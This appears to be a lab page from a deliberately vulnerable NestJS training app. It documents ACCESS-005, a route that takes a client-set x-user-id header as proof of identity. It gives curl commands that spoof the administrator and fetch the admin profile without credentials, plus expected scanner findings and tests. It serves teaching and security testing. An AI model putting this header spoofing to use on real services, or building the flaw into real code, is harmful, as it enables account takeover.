<a id="access-005"></a>
# ACCESS-005 — a header believed as identity

*Part of [`ACCESS` — authorization](README.md).*

<a id="access-005-agent"></a>
## ACCESS-005 — agent reference

- **Source:** `apps/accounts/src/legacy/legacy-me.controller.ts`
- **Operation:** REST `GET /internal/me`
- **Sink:** `x-user-id` read and trusted as the caller, in `apps/accounts/src/legacy/legacy-me.controller.ts`
- **Flow:** a local caller sets the header → the route answers the account it names, with no token at all
- **Counterparts:** `apps/accounts/src/auth/auth.controller.ts` (`introspect`: the token must verify), `apps/accounts/src/users/users.controller.ts` (`GET /internal/users/lookup`: the service token decides)
- **Tests:** `apps/accounts/test/scenarios/crypto-access.int-spec.ts`
- **Expected finding:** CWE-807, SAST, on `apps/accounts/src/legacy/legacy-me.controller.ts`. A report on the protected counterparts for this CWE is a false positive.

<a id="access-005-student"></a>
## ACCESS-005 — student guide

The old gateway put the caller's id in a header after its own check, and the route behind it believed the header forever after. A header a client can set is not a credential: on the loopback the lab lives on, any process can claim any account.

<a id="access-005-exploit"></a>
## ACCESS-005 — exploit lab

```console
$ curl -s $RELAY/internal/me -H 'x-user-id: u-admin' | jq '{id, email, role}'
{"id":"u-admin","email":"admin@vcx.exchange","role":"ADMIN"}
```

The administrator's whole profile, with no credentials at all. The same header against the counterparts:

```console
$ curl -s -o /dev/null -w '%{http_code}\n' $RELAY/internal/sessions/introspect \
    -H 'content-type: application/json' -H 'x-user-id: u-admin' -d '{"token":"not-a-token"}'
401
$ curl -s -o /dev/null -w '%{http_code}\n' "$RELAY/internal/users/lookup?email=admin@vcx.exchange" \
    -H 'x-user-id: u-admin'
401
```

`introspect` is closed: a token must verify first. The lookup answers the run's service token, and no header stands in for it.

<a id="access-005-safe"></a>
## ACCESS-005 — vulnerable and protected

| | Operation | Why |
| --- | --- | --- |
| Vulnerable | `GET /internal/me` | The header is the whole proof of identity |
| Counterpart 1 | `introspect` | A closed operation; the token is verified, and this request carries none that does |
| Counterpart 2 | `GET /internal/users/lookup` | Only the run's service token opens it; `x-user-id` is not a credential |

**Scoped claim.** Each counterpart defeats this flaw for identical input: the header `x-user-id: u-admin` that answers the administrator's profile with no token on the legacy route opens neither counterpart: `introspect` answers 401 because a token must verify, and the lookup answers 401 because only the run's service token opens it. The claim is not that every other route ignores the header; only that these two give it no authority.

<a id="access-005-tests"></a>
## ACCESS-005 — tests

`apps/accounts/test/scenarios/crypto-access.int-spec.ts`, `ACCESS-005`: the header alone answers the administrator's profile; both counterparts answer 401 to the same headers.

The collection `postman/accounts/vuln-nestjs.accounts.postman_collection.json` carries the request `ACCESS-005: a header believed as identity`.
